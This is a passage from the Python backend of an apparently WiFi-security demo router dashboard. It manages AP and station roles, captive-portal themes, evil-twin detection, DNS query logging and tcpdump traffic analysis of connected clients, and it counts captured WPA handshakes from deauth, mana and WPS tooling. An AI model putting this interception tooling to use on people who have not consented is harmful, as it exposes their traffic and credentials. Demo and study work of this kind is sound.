        run_quiet(["uci", "set", f"wireless.{cfg['ap_section']}.disabled=1"])
        run_quiet(["uci", "set", f"wireless.{cfg['sta_section']}.disabled=1"])
    else:  # "ap"
        run_quiet(["ifdown", cfg["network"]])
        run_quiet(["uci", "set", f"wireless.{cfg['sta_section']}.disabled=1"])
        run_quiet(["uci", "set", f"wireless.{cfg['ap_section']}.disabled=0"])

    # These two actually determine whether anything real happened. The
    # uci set calls above just edit the staged config file in memory --
    # cheap and basically can't fail. "commit" writes that to disk, and
    # "wifi reload" is what actually tells the radio hardware to pick
    # up the new config. If either of these fails or times out, the
    # role did NOT change on the real radio, so we say so instead of
    # reporting the success message below.
    ok, msg = run_checked(["uci", "commit", "wireless"])
    if not ok:
        return False, f"uci commit failed, role NOT changed: {msg}"

    ok, msg = run_checked(["wifi", "reload"], timeout=25)
    if not ok:
        return False, f"uci was updated but 'wifi reload' failed to apply it: {msg}"

    if role == "sta":
        # wifi reload creates the STA-mode netdev (e.g. phy1-sta0), but
        # -- unlike an AP interface, which hostapd brings up itself as
        # part of starting the AP -- leaves it administratively DOWN.
        #
        # A raw `ip link set <ifname> up` does NOT fix this: netifd
        # owns this device's up/down state (it's tied to whether the
        # device's logical network -- "wwan"/"wwan0" -- has been
        # started), and reconciles the device back to DOWN the next
        # time it runs, silently undoing the manual flip. `ifup` on
        # the logical network is the sanctioned way to bring the
        # device up in a way that actually sticks -- it's the same
        # mechanism /api/uplink/connect already relies on, just
        # triggered earlier here so there's something to Scan with
        # before an SSID/password has even been chosen yet.
        ok, msg = run_checked(["ifup", cfg["network"]], timeout=15)
        if not ok:
            # The role change itself already succeeded by this point --
            # only bringing the interface up afterward failed -- so
            # this is a soft warning tacked onto a true success, not a
            # hard failure.
            return True, f"{radio} set to sta, but bringing the interface up failed: {msg}"

    return True, f"{radio} set to {role}"


def get_ap_config(radio):
    """
    `radio`'s own AP SSID, plus whether it's currently password-
    protected or open -- read straight from uci, which works even if
    the radio is presently in STA role or Off (so you can set up an
    SSID/password ahead of switching it into AP role later).

    Deliberately never returns the actual password value, same
    reasoning as /api/auth/change_password never echoing back the
    current dashboard password -- a GET endpoint just shouldn't hand
    a stored secret back out, even to the one person who already
    knows it.
    """
    cfg = CONFIG["RADIOS"].get(radio)
    if not cfg:
        return None
    ssid = run_quiet(["uci", "get", f"wireless.{cfg['ap_section']}.ssid"]).strip()
    encryption = run_quiet(["uci", "get", f"wireless.{cfg['ap_section']}.encryption"]).strip()
    return {"ssid": ssid, "open": encryption in ("", "none")}


def get_ap_qr(radio):
    """
    Build a "scan to join" WiFi QR for `radio`'s AP. Unlike
    get_ap_config() -- which deliberately never returns the password --
    this DOES read the key, because encoding it is the whole point of a
    join QR. We bake it into the QR image (SVG) rather than handing the
    raw string back as JSON text, so the secret still isn't echoed as
    plain text, only as the scannable code the operator chooses to show.
    """
    cfg = CONFIG["RADIOS"].get(radio)
    if not cfg:
        return {"ok": False, "message": f"unknown radio '{radio}'"}
    section = cfg["ap_section"]
    ssid = run_quiet(["uci", "get", f"wireless.{section}.ssid"]).strip()
    if not ssid or ssid.startswith("error:"):
        return {"ok": False, "message": "No SSID set on this radio's AP yet."}
    encryption = run_quiet(["uci", "get", f"wireless.{section}.encryption"]).strip()
    is_open = encryption in ("", "none")
    key = "" if is_open else run_quiet(["uci", "get", f"wireless.{section}.key"]).strip()
    if key.startswith("error:"):
        key = ""
    payload = qr.wifi_payload(ssid, key, auth="nopass" if is_open else "WPA")
    try:
        svg = qr.make_svg(payload, scale=6, quiet=4)
    except Exception as e:
        return {"ok": False, "message": f"couldn't build QR: {e}"}
    # Return the SSID + open/closed for the caption, and the SVG. The
    # password is only inside the SVG, never as a separate JSON field.
    return {"ok": True, "ssid": ssid, "open": is_open, "svg": svg}


def set_ap_config(radio, ssid, password):
    """
    Changes what `radio`'s own AP broadcasts: its SSID, and optionally
    a WPA2-PSK password (an empty password means a fully open
    network). Same uci pattern /api/uplink/connect already uses for
    the STA side of a radio, just applied to the AP section instead.

    Writing these values is allowed no matter which role the radio is
    CURRENTLY in. If it's already in AP role, the `wifi reload` below
    makes the new SSID/password live immediately -- changing it "on
    the fly" while it's broadcasting. If it's in STA role or Off, this
    just saves the new values for whenever it's switched back to AP
    role later.
    """
    cfg = CONFIG["RADIOS"].get(radio)
    if not cfg:
        return False, f"unknown radio '{radio}'"
    if not ssid:
        return False, "SSID is required."
    if len(ssid.encode("utf-8")) > 32:
        return False, "SSID is too long -- 802.11 allows at most 32 bytes."
    if password and len(password) < 8:
        return False, "WPA2 passwords need to be at least 8 characters -- leave it blank instead for an open network."

    section = cfg["ap_section"]
    run_quiet(["uci", "set", f"wireless.{section}.ssid={ssid}"])
    if password:
        run_quiet(["uci", "set", f"wireless.{section}.encryption=psk2"])
        run_quiet(["uci", "set", f"wireless.{section}.key={password}"])
    else:
        run_quiet(["uci", "set", f"wireless.{section}.encryption=none"])
        # Clean up any old password rather than leaving it sitting in
        # the config, unused, now that this network is open.
        run_quiet(["uci", "delete", f"wireless.{section}.key"])

    # Same reasoning as set_radio_role() above: these two calls are the
    # ones that actually matter, so their success gets checked instead
    # of assumed.
    ok, msg = run_checked(["uci", "commit", "wireless"])
    if not ok:
        return False, f"uci commit failed, AP settings NOT changed: {msg}"

    ok, msg = run_checked(["wifi", "reload"], timeout=25)
    if not ok:
        return False, f"uci was updated but 'wifi reload' failed to apply it: {msg}"

    return True, f"{radio}'s AP updated -- SSID '{ssid}', {'password set' if password else 'open'}."


def get_active_portal():
    """
    Return the filename of the opennds ThemeSpec script currently active
    (e.g. 'theme_kitsune.sh'), or None if it can't be read.

    We read it straight from uci -- the same value the opennds config
    uses -- so the dashboard always reflects the real live setting, not
    a cached guess.
    """
    path = run_quiet(["uci", "get", "opennds.@opennds[0].themespec_path"])
    if not path or path.startswith("error:"):
        return None
    return os.path.basename(path.strip())


def list_portals():
    """
    Return (portals, active_id): the known portals whose script actually
    exists in OPENNDS_THEME_DIR, each flagged with whether it's the one
    currently active. Scripts named in PORTALS but not present on disk
    are skipped, so a box missing a theme file just won't list it.
    """
    active = get_active_portal()
    portals = []
    for script, meta in PORTALS.items():
        if os.path.exists(os.path.join(OPENNDS_THEME_DIR, script)):
            portals.append({
                "id": script,
                "name": meta["name"],
                "description": meta["description"],
                "active": (script == active),
            })
    return portals, active


def set_active_portal(script):
    """
    Switch the captive portal to `script` (a ThemeSpec filename from
    PORTALS): point opennds's themespec_path at it, commit, and restart
    opennds so the new splash takes effect.

    Validation first: only a filename that's BOTH in our PORTALS allow-
    list AND present on disk is accepted -- never an arbitrary path from
    the request -- so this can't be used to point opennds at some other
    file on the box.

    A restart (not a reload) is required because opennds only reads the
    ThemeSpec at startup. It briefly drops anyone currently sitting on
    the splash page, which is fine when you're deliberately switching
    between demos.
    """
    if script not in PORTALS:
        return False, "Unknown portal."
    full = os.path.join(OPENNDS_THEME_DIR, script)
    if not os.path.exists(full):
        return False, f"{script} isn't installed on the router yet -- copy it into {OPENNDS_THEME_DIR} first."

    ok, msg = run_checked(["uci", "set", f"opennds.@opennds[0].themespec_path={full}"])
    if not ok:
        return False, f"uci set failed, portal NOT changed: {msg}"
    ok, msg = run_checked(["uci", "commit", "opennds"])
    if not ok:
        return False, f"uci commit failed: {msg}"
    # opennds can take a few seconds to come back up, so give the restart
    # a generous timeout before we call it a failure.
    ok, msg = run_checked(["/etc/init.d/opennds", "restart"], timeout=30)
    if not ok:
        return False, f"themespec was set but opennds didn't restart cleanly: {msg}"

    return True, f"Captive portal switched to '{PORTALS[script]['name']}'."


def get_portal_power():
    """
    True if the captive portal (opennds) is currently running. We check
    for a live process rather than the uci 'enabled' flag, so this
    reflects reality even if the two ever drift apart.
    """
    return bool(run_quiet(["pidof", "opennds"]).strip())


def set_portal_power(on):
    """
    Turn the whole captive portal on or off. Off = stop opennds, so
    clients associate and get straight through with no splash page at
    all; On = start it back up with whatever ThemeSpec is selected.

    The choice is also written to uci (enabled flag) so it survives a
    reboot, not just until the next restart.
    """
    ok, msg = run_checked(["uci", "set", f"opennds.@opennds[0].enabled={'1' if on else '0'}"])
    if not ok:
        return False, f"uci set failed: {msg}"
    ok, msg = run_checked(["uci", "commit", "opennds"])
    if not ok:
        return False, f"uci commit failed: {msg}"
    action = "start" if on else "stop"
    ok, msg = run_checked(["/etc/init.d/opennds", action], timeout=30)
    if not ok:
        return False, f"opennds {action} failed: {msg}"
    return True, (
        "Captive portal is ON." if on
        else "Captive portal is OFF -- clients now pass straight through, no splash."
    )


def detect_evil_twins():
    """
    Flag possible 'evil twins' in the latest recon scan: a named network
    (ESSID) being broadcast by more than one BSSID. That's the signature
    of someone standing up a look-alike AP with a real network's name to
    lure clients.

    Returns a list of {essid, aps:[...]} -- one per conflicting network,
    most-BSSIDs-first. Notes:
      * Blank ESSIDs (hidden networks) are skipped -- lots of unrelated
        hidden APs share a blank name and that isn't a twin.
      * Same name on two BSSIDs CAN be innocent (a real network with
        several access points, or a mesh), so this is a "worth a look"
        flag, not proof -- the dashboard says so.
    """
    csv_path = find_latest_recon_csv()
    if not csv_path:
        return []
    aps = parse_recon_aps(csv_path)
    # Group APs by ESSID, de-duplicating by BSSID (airodump can list the
    # same AP more than once across the scan).
    by_essid = {}
    for ap in aps:
        essid = ap.get("essid", "").strip()
        bssid = ap.get("bssid", "").strip()
        if not essid or not bssid or essid.lower() == "essid":
            continue
        by_essid.setdefault(essid, {})[bssid] = ap
    twins = []
    for essid, bssid_map in by_essid.items():
        if len(bssid_map) >= 2:
            twins.append({"essid": essid, "aps": list(bssid_map.values())})
    # Most-suspicious (most BSSIDs under one name) first.
    twins.sort(key=lambda t: len(t["aps"]), reverse=True)
    return twins


def _dhcp_lease_map():
    """
    MAC (upper-case) -> {"ip", "hostname"} from dnsmasq's lease file.
    These are the devices that have taken a DHCP lease from US -- i.e.
    actually joined our AP -- so it's how we attach an IP and a hostname
    to a client MAC. A device not on our network simply won't be here.
    """
    leases = {}
    for path in ("/tmp/dhcp.leases", "/var/dhcp.leases"):
        try:
            with open(path) as f:
                for line in f:
                    # dnsmasq format: <expiry> <mac> <ip> <hostname> <clientid>
                    parts = line.split()
                    if len(parts) >= 4:
                        host = parts[3]
                        leases[parts[1].upper()] = {
                            "ip": parts[2],
                            "hostname": "" if host == "*" else host,
                        }
            break  # first file that opened wins
        except OSError:
            continue
    return leases


def _recon_bssid_map():
    """
    BSSID (upper-case) -> {"essid", "channel", "signal"} from the latest
    recon scan. Lets us attach a network name, channel and signal to a
    MAC we've only seen over the air (an AP, or the AP a client joined).
    Empty if no recon scan has been run yet.
    """
    out = {}
    csv_path = find_latest_recon_csv()
    if not csv_path:
        return out
    for ap in parse_recon_aps(csv_path):
        b = ap.get("bssid", "").strip().upper()
        if b and b != "BSSID":
            out[b] = {
                "essid": ap.get("essid", "").strip(),
                "channel": ap.get("channel", "").strip(),
                "signal": ap.get("power", "").strip(),
            }
    return out


# ------------------------------------------------------------------
# "Clear" actions -- wipe the data behind a section (or everything).
# Each target maps to a specific, allow-listed action so a bad/unknown
# target can't be used to delete arbitrary things. CONFIG lists (known
# networks, SSID pool, filters, spoof rules) are only cleared when
# their OWN section is cleared -- never by "everything"/"all_logs".
# ------------------------------------------------------------------
# When DNS-seen was last cleared: get_dns_seen() hides lookups older
# than this (we can't truncate the system log, so we filter by time).
_dns_seen_cleared_at = 0.0

_ALL_LOG_FILES = ["recon.log", "capture.log", "deauth.log", "kto.log", "wps.log",
                  "mana.log", "mana_dns.log", "wids.log", "locate.log", "csa.log"]


def _truncate_file(path):
    try:
        open(path, "w").close()
        return True
    except OSError:
        return False


def _delete_prefixed(directory, prefix):
    """Delete every file in `directory` whose name starts with `prefix`.
    Returns how many were removed."""
    n = 0
    try:
        for f in os.listdir(directory):
            if f.startswith(prefix):
                try:
                    os.remove(os.path.join(directory, f))
                    n += 1
                except OSError:
                    pass
    except OSError:
        pass
    return n


def _remove_file(path):
    try:
        os.remove(path)
    except OSError:
        pass


def _clear_all_logs():
    for name in _ALL_LOG_FILES:
        _truncate_file(os.path.join(LOGS_DIR, name))


def do_clear(target):
    """
    Perform one allow-listed clear action. Returns (ok, message).
    """
    global _RECON_HISTORY_CACHE, _RECON_HISTORY_LAST_WRITE, _dns_seen_cleared_at

    def _log(name):
        return _truncate_file(os.path.join(LOGS_DIR, name))

    def _clear_recon_history():
        try:
            with open(RECON_HISTORY_FILE, "w") as f:
                f.write("{}")
        except OSError:
            pass
        _RECON_HISTORY_CACHE = {}
        _RECON_HISTORY_LAST_WRITE = 0.0

    if target == "recon":
        # Discovered APs / Clients / Evil-twin all come from the recon
        # scan files; drop them and the recon log.
        _delete_prefixed(CAPTURES_DIR, "recon-")
        _log("recon.log")
    elif target == "recon_history":
        _clear_recon_history()
    elif target == "captures":
        _delete_prefixed(CAPTURES_DIR, "capture-")
        _log("capture.log")
    elif target == "deauth":
        _log("deauth.log")
    elif target == "kto":
        _log("kto.log")
    elif target == "wps":
        _log("wps.log")
    elif target == "mana":
        _log("mana.log")
    elif target == "dns_log":
        _log("mana_dns.log")
    elif target == "wids":
        # One shared log feeds Alerts + PMF posture + Client PMF, so
        # clearing it clears all three together.
        _log("wids.log")
    elif target == "locate":
        _log("locate.log")
    elif target == "csa":
        _log("csa.log")
    elif target == "dns_seen":
        _dns_seen_cleared_at = time.time()
    elif target == "known_networks":
        save_known_networks([])
    elif target == "ssid_pool":
        _truncate_file(MANA_SSID_POOL_FILE)
    elif target == "client_filters":
        _truncate_file(MANA_ACCEPT_FILE)
        _truncate_file(MANA_DENY_FILE)
        _remove_file(MANA_FILTERS_FILE)   # missing -> loader uses defaults
    elif target == "spoof_rules":
        # Strip the address=/domain/ip override lines from the mana
        # dnsmasq conf, keeping everything else. Takes effect on the
        # next DNS (re)start.
        try:
            with open(_mana_dns_conf_path) as f:
                kept = [ln for ln in f if not ln.lstrip().startswith("address=/")]
            with open(_mana_dns_conf_path, "w") as f:
                f.writelines(kept)
        except OSError:
            pass
    elif target == "all_logs":
        _clear_all_logs()
    elif target == "everything":
        # All transient DATA + logs, but NOT config lists.
        _delete_prefixed(CAPTURES_DIR, "recon-")
        _delete_prefixed(CAPTURES_DIR, "capture-")
        _clear_recon_history()
        _clear_all_logs()
        _dns_seen_cleared_at = time.time()
    else:
        return False, f"unknown clear target '{target}'"
    return True, f"cleared: {target}"


def get_session_stats():
    """
    A fun 'scoreboard' of what this box has done this session. Everything
    is COUNTED from files/logs already on disk -- nothing new is recorded
    or captured just to show these numbers.
    """
    # pcap captures sitting on disk
    captures = 0
    if os.path.isdir(CAPTURES_DIR):
        captures = len([f for f in os.listdir(CAPTURES_DIR) if f.endswith(".pcap")])

    # WPA handshakes the deauth job has logged
    handshakes = 0
    deauth_log = os.path.join(LOGS_DIR, "deauth.log")
    if os.path.exists(deauth_log):
        handshakes = sum(
            1 for line in tail_lines(deauth_log, n=5000) if "HANDSHAKE CAPTURED" in line
        )

    # APs + client stations seen in the most recent recon scan
    aps_seen = 0
    clients_seen = 0
    csv_path = find_latest_recon_csv()
    if csv_path:
        aps_seen = len(parse_recon_aps(csv_path))
        clients_seen = len(parse_recon_clients(csv_path))

    # How long the dashboard process has been up.
    uptime_secs = int(time.time() - DASHBOARD_START)

    return {
        "captures": captures,
        "handshakes": handshakes,
        "aps_seen": aps_seen,
        "clients_seen": clients_seen,
        "uptime_secs": uptime_secs,
    }


# ------------------------------------------------------------------
# DNS-seen: show the DNS lookups devices on the AP are making. This is
# a "watch what your phone quietly phones home to" awareness demo.
#
# It's OFF by default and gated behind an explicit toggle, because
# logging every connected client's DNS queries is sensitive -- you only
# turn it on for a consenting demo, not as a standing surveillance tap.
# When on, dnsmasq logs each query to syslog (logread); we parse those
# lines back out. Turning it off restores dnsmasq to quiet.
# ------------------------------------------------------------------
# dnsmasq's real log line looks like:
#   dnsmasq[1]: 249 192.168.2.5/44270 query[A] example.com from 192.168.2.5
# -- note the sequence id and client/port sit BETWEEN "dnsmasq[pid]:" and
# "query[...]", so we match the "query[TYPE] domain from client" part
# wherever it appears in the line rather than assuming it's glued to the
# pid (which is what the first version got wrong -> zero matches).
_DNS_QUERY_RE = re.compile(r"query\[([A-Z0-9]+)\]\s+(\S+)\s+from\s+(\S+)")


def get_dns_logging():
    """True if dnsmasq query logging (logqueries) is currently enabled."""
    return run_quiet(["uci", "get", "dhcp.@dnsmasq[0].logqueries"]).strip() == "1"


def set_dns_logging(on):
    """
    Turn dnsmasq query logging on or off (uci logqueries) and restart
    dnsmasq so it takes effect. On = queries start showing up in logread
    for get_dns_seen() to parse; off = dnsmasq goes quiet again.
    """
    ok, msg = run_checked(["uci", "set", f"dhcp.@dnsmasq[0].logqueries={'1' if on else '0'}"])
    if not ok:
        return False, f"uci set failed: {msg}"
    ok, msg = run_checked(["uci", "commit", "dhcp"])
    if not ok:
        return False, f"uci commit failed: {msg}"
    ok, msg = run_checked(["/etc/init.d/dnsmasq", "restart"], timeout=20)
    if not ok:
        return False, f"dnsmasq restart failed: {msg}"
    return True, f"DNS query logging {'enabled' if on else 'disabled'}."


def get_dns_seen(limit=120):
    """
    Parse recent dnsmasq query lines out of the system log into a list of
    {domain, qtype, client, count} -- aggregated so a domain queried 30
    times shows once with count 30, most-recent-first. Only meaningful
    while logging is enabled (otherwise there are no query lines to find).
    """
    out = run_quiet(["logread"])
    if not out or out.startswith("error:"):
        return []
    # Walk newest-to-oldest so the first time we see a domain is its most
    # recent hit; keep insertion order for "most recent first".
    seen = {}
    for line in reversed(out.splitlines()):
        m = _DNS_QUERY_RE.search(line)
        if not m:
            continue
        # Honour a "Clear" on the DNS-seen panel: we can't truncate the
        # system log, so hide any lookup older than the clear time. The
        # logread line begins with e.g. "Thu Nov 12 00:09:19 2026".
        if _dns_seen_cleared_at:
            try:
                ts = time.mktime(time.strptime(line[:24], "%a %b %d %H:%M:%S %Y"))
                if ts < _dns_seen_cleared_at:
                    continue
            except (ValueError, OverflowError):
                pass  # unparseable timestamp -> don't hide it
        qtype, domain, client = m.group(1), m.group(2), m.group(3)
        # Skip the router's own lookups (127.0.0.1 / ::1) -- those aren't a
        # client on the network, just the box resolving things for itself,
        # and they'd otherwise clutter the demo table.
        if client in ("127.0.0.1", "::1"):
            continue
        key = (domain, client)
        if key in seen:
            seen[key]["count"] += 1
        else:
            seen[key] = {"domain": domain, "qtype": qtype, "client": client, "count": 1}
            if len(seen) >= limit:
                break
    return list(seen.values())


# ------------------------------------------------------------------
# Channel utilization: how busy each WiFi channel is, from the radio's
# own survey data (iw ... survey dump). "busy time / active time" is the
# fraction of the time the channel had energy on it -- a quick read of
# which channels are congested.
# ------------------------------------------------------------------
def get_channel_survey():
    """
    Return per-channel airtime stats from `iw dev <iface> survey dump`,
    as a list of {freq, busy_pct, noise, in_use}. Uses the monitor
    interface if it's up (it hops channels, so it collects several),
    otherwise the AP interface (just its own channel).

    busy_pct = channel busy time / channel active time. Channels the
    radio never visited report no active time and are skipped.
    """
    iface = "mon0" if os.path.isdir("/sys/class/net/mon0") else "phy0-ap0"
    out = run_quiet(["iw", "dev", iface, "survey", "dump"])
    if not out or out.startswith("error:"):
        return []

    channels = []
    cur = None
    for raw in out.splitlines():
        line = raw.strip()
        if line.startswith("frequency:"):
            # Start of a new channel block. Flush the previous one.
            if cur and cur.get("active"):
                cur["busy_pct"] = round(100.0 * cur["busy"] / cur["active"], 1) if cur["active"] else 0.0
                channels.append(cur)
            freq = line.split(":")[1].strip().split()[0]
            cur = {"freq": freq, "active": 0, "busy": 0, "noise": None,
                   "in_use": "[in use]" in line}
        elif cur is not None:
            if line.startswith("noise:"):
                cur["noise"] = line.split(":")[1].strip().split()[0]
            elif line.startswith("channel active time:"):
                cur["active"] = int(line.split(":")[1].strip().split()[0])
            elif line.startswith("channel busy time:"):
                cur["busy"] = int(line.split(":")[1].strip().split()[0])
    # Flush the last block.
    if cur and cur.get("active"):
        cur["busy_pct"] = round(100.0 * cur["busy"] / cur["active"], 1) if cur["active"] else 0.0
        channels.append(cur)

    # Trim the internal running totals before returning; keep the summary.
    out_rows = []
    for c in channels:
        out_rows.append({
            "freq": c["freq"],
            "busy_pct": c.get("busy_pct", 0.0),
            "noise": c["noise"],
            "in_use": c["in_use"],
        })
    # Busiest first.
    out_rows.sort(key=lambda c: c["busy_pct"], reverse=True)
    return out_rows


def _iface_is_up(ifname):
    """
    True if `ip link show <ifname>` reports the UP flag set. Checked as
    an exact flag match (not a substring) because the flags list can
    also contain "LOWER_UP", which would false-positive on a naive
    "UP" in state check.
    """
    state = run_quiet(["ip", "link", "show", ifname])
    if "<" not in state or ">" not in state:
        return False
    flags = state.split("<", 1)[1].split(">", 1)[0].split(",")
    return "UP" in flags


# ------------------------------------------------------------------
# Wave 2b: one-shot traffic analysis from a short tcpdump capture.
#
# We capture a few seconds of client traffic to a tiny pcap in /tmp
# (RAM -- never touches flash), then read that same file back three
# different ways:
#   * protocol breakdown  -- packets/bytes bucketed by well-known port
#   * top talkers         -- bytes summed per client device
#   * mDNS/SSDP discovery -- the device + service names clients broadcast
#
# tshark would do all this with its -z stats, but it isn't packaged
# for this OpenWrt target, so we parse tcpdump's text output instead.
# ------------------------------------------------------------------

# Well-known service ports -> friendly protocol label. The "service"
# port of a flow is the LOWER of its two ports (the client's ephemeral
# port is always the high one), so we classify on min(src, dst).
_PORT_NAMES = {
    443: "HTTPS / QUIC", 80: "HTTP", 53: "DNS", 5353: "mDNS",
    1900: "SSDP", 123: "NTP", 22: "SSH", 25: "SMTP", 465: "SMTPS",
    587: "SMTP (submission)", 143: "IMAP", 993: "IMAPS", 110: "POP3",
    995: "POP3S", 67: "DHCP", 68: "DHCP", 3478: "STUN", 5223: "APNs push",
    853: "DNS-over-TLS", 8080: "HTTP-alt", 8443: "HTTPS-alt",
}

# A tcpdump line (with "-nn -t") for an IP packet that has ports, e.g.
#   IP 192.168.2.5.51514 > 93.184.216.34.443: tcp 517
#   IP6 fe80::1.5353 > ff02::fb.5353: UDP, length 44
# groups: 1/2 = src addr/port, 3/4 = dst addr/port, 5 = the rest of the
# line (which carries the protocol word and/or the length).
_PKT_RE = re.compile(r"^IP6?\s+(\S+?)\.(\d+)\s+>\s+(\S+?)\.(\d+):\s+(.*)$")

# Service type like "_airplay._tcp.local" and host like "someones-phone.local".
_MDNS_SERVICE_RE = re.compile(r"_[\w-]+\._(?:tcp|udp)\.local")
_MDNS_HOST_RE = re.compile(r"\b([\w-]+\.local)\b")


def _is_private_ip(ip):
    """
    True for an RFC1918 / link-local address -- i.e. a device on OUR
    LAN rather than something out on the internet. Used to decide which
    end of a packet is "the client" for the top-talkers tally.
    """
    if ip.startswith(("192.168.", "10.", "169.254.")):
        return True
    # 172.16.0.0 - 172.31.255.255
    if ip.startswith("172."):
        try:
            return 16 <= int(ip.split(".")[1]) <= 31
        except (IndexError, ValueError):
            return False
    return False


def get_client_iface():
    """
    The interface carrying client IP traffic -- what we point tcpdump
    at. Prefer a LAN bridge, then the AP netdev (phy0-ap0, the one
    opennds also uses), then any up interface holding a private address.
    """
    for cand in ("br-lan", "phy0-ap0"):
        if os.path.isdir(f"/sys/class/net/{cand}") and _iface_is_up(cand):
            return cand
    out = run_quiet(["ip", "-o", "-4", "addr", "show"])
    for line in out.splitlines():
        parts = line.split()
        # `ip -o -4 addr` columns: "<idx>: <ifname> inet <addr>/<cidr> ..."
        if len(parts) >= 4 and parts[1] != "lo":
            addr = parts[3].split("/")[0]
            if _is_private_ip(addr):
                return parts[1]
    return "phy0-ap0"


def _tcpdump_read(args, timeout=25):
    """
    Run `tcpdump <args>` against an already-captured pcap and return its
    stdout text. Separate from run_quiet() because reading a few thousand
    packets back can take longer than run_quiet()'s 5-second ceiling.
    """
    try:
        r = subprocess.run(["tcpdump"] + args, capture_output=True,
                           text=True, timeout=timeout)
        # Packets print on stdout; the "N packets read" note goes to
        # stderr, which we don't need.
        return r.stdout
    except Exception as e:
        return f"error: {e}"


def _parse_protocols_talkers(pcap):
    """
    One pass over the capture: tally packets+bytes per protocol, and
    bytes per client device. Returns (protocols, talkers) -- each a
    list of dicts, sorted biggest-first.
    """
    out = _tcpdump_read(["-nn", "-q", "-t", "-r", pcap])
    protos = {}    # label    -> [packets, bytes]
    talkers = {}   # clientIP -> [packets, bytes]
    for raw in out.splitlines():
        m = _PKT_RE.match(raw.strip())
        if not m:
            continue
        src, sport, dst, dport, tail = (
            m.group(1), int(m.group(2)), m.group(3), int(m.group(4)), m.group(5))
        # Length: UDP tail is "UDP, length 44"; TCP tail is "tcp 517".
        mlen = re.search(r"length (\d+)", tail)
        if mlen:
            length = int(mlen.group(1))
        else:
            mtail = re.search(r"(\d+)\s*$", tail)
            length = int(mtail.group(1)) if mtail else 0
        # Protocol bucket keyed on the lower (service) port.
        svc = min(sport, dport)
        label = _PORT_NAMES.get(svc, f"Other :{svc}")
        p = protos.setdefault(label, [0, 0])
        p[0] += 1
        p[1] += length
        # Credit the LAN end of the flow as the "talker".
        client = src if _is_private_ip(src) else (dst if _is_private_ip(dst) else src)
        t = talkers.setdefault(client, [0, 0])
        t[0] += 1
        t[1] += length
    proto_rows = [{"proto": k, "packets": v[0], "bytes": v[1]}
                  for k, v in protos.items()]
    proto_rows.sort(key=lambda r: r["bytes"], reverse=True)
    talker_rows = [{"client": k, "packets": v[0], "bytes": v[1]}
                   for k, v in talkers.items()]
    talker_rows.sort(key=lambda r: r["bytes"], reverse=True)
    return proto_rows, talker_rows[:12]


def _parse_discovery(pcap):
    """
    Pull device/service names out of mDNS (5353) and SSDP (1900)
    multicast chatter -- how phones, TVs, printers and speakers
    announce themselves. All passive; we only read what they shout.
    Returns a list of {client, detail, kind} dicts.
    """
    found = {}   # (client, detail) -> kind  (dict preserves first-seen order)

    # --- SSDP: HTTP-like text payload, readable with -A. The device
    # name/type lives in the SERVER:/ST:/NT:/USN: payload lines, not the
    # header line, so we track the sender from each header line and then
    # scan the payload lines under it. ---
    ssdp = _tcpdump_read(["-nn", "-t", "-A", "-s", "600", "-r", pcap, "udp port 1900"])
    cur_ip = None
    for raw in ssdp.splitlines():
        h = _PKT_RE.match(raw.strip())
        if h:
            cur_ip = h.group(1)
            continue
        s = raw.strip()
        s_up = s.upper()
        if cur_ip and s_up.startswith(("SERVER:", "ST:", "NT:", "USN:")):
            detail = s.split(":", 1)[1].strip()[:90]
            if detail:
                found.setdefault((cur_ip, detail), "SSDP")

    # --- mDNS: the default decode prints the queried/answered names
    # inline on the same line as the sender, so one pass does it. ---
    mdns = _tcpdump_read(["-nn", "-t", "-s", "600", "-r", pcap, "udp port 5353"])
    for raw in mdns.splitlines():
        line = raw.strip()
        h = _PKT_RE.match(line)
        if not h:
            continue
        ip = h.group(1)
        for svc in _MDNS_SERVICE_RE.findall(line):
            found.setdefault((ip, svc), "mDNS")
        for host in _MDNS_HOST_RE.findall(line):
            # Skip the trailing ".local" labels of a service name
            # (e.g. "tcp.local") -- those aren't real hostnames.
            if host.lower() in ("tcp.local", "udp.local"):
                continue
            found.setdefault((ip, host), "mDNS")

    return [{"client": k[0], "detail": k[1], "kind": v}
            for k, v in found.items()][:40]


def capture_and_analyze(seconds=8, iface=None, max_pkts=None):
    """
    Capture `seconds` of traffic on the client-facing interface to a
    throwaway pcap in /tmp, then analyse it three ways. Returns a dict
    the dashboard renders directly.
    """
    if iface is None:
        iface = get_client_iface()
    # Scale the packet ceiling to the capture length so a longer window
    # isn't cut short on a busy network -- but keep a hard cap so /tmp
    # (RAM) can't balloon. At ~600 bytes/pkt, 60000 pkts ~= 36 MB.
    if max_pkts is None:
        max_pkts = min(60000, max(5000, seconds * 2000))
    # Unique temp file per call (in /tmp -> RAM) so two captures running
    # at once can't clobber each other's pcap. Cleaned up at the end.
    pcap = f"/tmp/foxcap-{os.getpid()}-{int(time.time())}.pcap"
    # Start tcpdump directly and stop it from Python after `seconds`.
    # (We deliberately do NOT shell out to the `timeout` command -- this
    # busybox build doesn't ship the timeout applet, so that route fails
    # with "No such file or directory: 'timeout'".)
    #   -c caps packets so a busy network can't balloon RAM;
    #   -U writes each packet straight to disk so nothing's lost when we
    #      stop it; SIGTERM makes tcpdump flush and close the pcap cleanly.
    cap_cmd = ["tcpdump", "-i", iface, "-nn", "-s", "600", "-U",
               "-c", str(max_pkts), "-w", pcap]
    try:
        proc = subprocess.Popen(cap_cmd, stdout=subprocess.DEVNULL,
                                stderr=subprocess.PIPE, text=True)
    except Exception as e:
        return {"ok": False, "iface": iface, "message": f"capture failed: {e}",
                "protocols": [], "talkers": [], "discovered": []}
    try:
        # If tcpdump exits on its own first (hit -c, or errored), wait()
        # returns early; otherwise we let it run the full window.
        _, err = proc.communicate(timeout=seconds)
        if proc.returncode not in (0, None) and (not os.path.exists(pcap) or os.path.getsize(pcap) < 40):
            # tcpdump bailed immediately (bad iface, no permission, etc.)
            reason = (err or "").strip().splitlines()[-1] if err else f"exit {proc.returncode}"
            return {"ok": False, "iface": iface,
                    "message": f"tcpdump couldn't capture on {iface}: {reason}",
                    "protocols": [], "talkers": [], "discovered": []}
    except subprocess.TimeoutExpired:
        # The normal path: the window elapsed, so stop the capture.
        proc.terminate()                 # SIGTERM -> flush + close pcap
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc.kill()                  # last resort if it won't stop
    if not os.path.exists(pcap) or os.path.getsize(pcap) < 40:
        return {"ok": False, "iface": iface,
                "message": "No packets captured -- is a client connected and browsing?",
                "protocols": [], "talkers": [], "discovered": []}
    try:
        protocols, talkers = _parse_protocols_talkers(pcap)
        discovered = _parse_discovery(pcap)
    finally:
        # Don't leave capture files piling up in RAM.
        try:
            os.remove(pcap)
        except OSError:
            pass
